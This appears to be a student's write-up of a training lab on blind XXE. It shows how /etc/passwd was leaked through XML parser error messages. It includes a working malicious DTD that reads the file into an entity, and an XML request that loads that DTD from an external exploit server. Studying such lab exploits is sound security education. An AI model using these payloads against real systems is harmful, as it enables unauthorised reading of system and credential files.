# Lab 6 — XXE: Exploiting blind XXE to retrieve data via error messages

**Level:** Practitioner | **Status:** Solved

## The goal: leak data with no OOB channel at all

Same fully-blind "Check stock" feature as [Lab 5](./lab-05.md), but this time the target is `/etc/passwd` and the win condition is retrieving it without any network side-channel — using the parser's own error message as the leak.

## Technique: force a parse error that echoes the file content

Host a malicious DTD that reads the target file into a parameter entity, then uses that entity's value as (part of) a file path the parser is guaranteed to fail to open:

```
<!ENTITY % file SYSTEM "file:///etc/passwd">
<!ENTITY % eval "<!ENTITY &#x25; error SYSTEM 'file:///nonexistent/%file;'>">
%eval;
%error;
```

Main request references the hosted DTD exactly as in the previous labs:
```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [ <!ENTITY % xxe SYSTEM "https://EXPLOIT-SERVER-ID.exploit-server.net/exploit"> %xxe; ]>
<stockCheck>
    <productId>1</productId>
    <storeId>1</storeId>
</stockCheck>
```

The parser tries to open a file literally named `/nonexistent/<contents of /etc/passwd>`, since `%file;` gets substituted straight into that path. That file obviously doesn't exist, so it throws a "file not found" exception — and that exception's error text includes the exact (invalid) path it tried, meaning the entire file's contents ride along in the error message, reflected directly back in the HTTP response. No Collaborator, no exploit-server access log needed — the leak comes straight back in the response body.

## Mistakes along the way

1. Sent the payload with the literal placeholder text `YOUR-EXPLOIT-SERVER-ID` still sitting in the DTD's `SYSTEM` URL instead of the real exploit server ID — produced an `UnknownHostException` naming that exact placeholder string, caught by reading the raw error text.
2. Next attempt dropped the required `exploit-` prefix from the exploit server domain (used `<ID>.exploit-server.net` instead of `exploit-<ID>.exploit-server.net`) — produced a second `UnknownHostException`, again for the malformed hostname, again caught by reading the exact string the error named.

## General lesson

When a blind sink can be forced into throwing a parser-level error — by feeding its own leaked data into something guaranteed to fail to resolve, like a bogus file path — that error text becomes the exfiltration channel itself, no OOB infrastructure required. And when something doesn't work, read the *exact* string in a Java exception message character-for-character: it usually names precisely what was malformed (a placeholder left in, a missing prefix, a duplicated path segment).

---

[← Lab 5](./lab-05.md) · [All XXE labs](./README.md) · [Lab 7 →](./lab-07.md)

